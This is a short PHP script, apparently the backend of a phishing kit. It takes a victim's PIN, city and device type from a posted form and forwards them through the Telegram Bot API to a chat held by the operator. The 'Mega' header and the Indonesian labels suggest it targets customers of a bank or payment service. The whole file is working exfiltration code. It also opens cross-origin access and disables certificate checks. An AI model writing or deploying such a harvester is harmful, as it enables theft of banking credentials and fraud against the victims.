<?php
header('Content-Type: text/html; charset=utf-8');
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: GET, POST, PUT, PATCH, DELETE, OPTIONS");
header("Access-Control-Allow-Headers: Content-Type, Authorization, X-Requested-With");
if (($_SERVER['REQUEST_METHOD'] ?? '') === 'OPTIONS') {
    http_response_code(204);
    exit;
}
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
// req/pin.php
include "./send.php";

$data = json_decode(file_get_contents('php://input'), true);

$pin = $data['pin'] ?? 'Tidak diketahui';
$kota = $data['current_city'] ?? 'Tidak diketahui'; 
$deviceType = $data['current_deviceType'] ?? 'Tidak diketahui';

$message = "Mega\n\n";

$message .= "𝐏𝐈𝐍: $pin\n\n";
$message .= "Kota: $kota\n";
$message .= "Device: $deviceType\n";

$url = "https://api.telegram.org/bot{$id_bot}/sendMessage";
$params = [
    'chat_id' => $telegram_id,
    'text' => $message,
    'parse_mode' => 'HTML'
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 10);

$result = curl_exec($ch);
curl_close($ch);

echo 'ok';
?>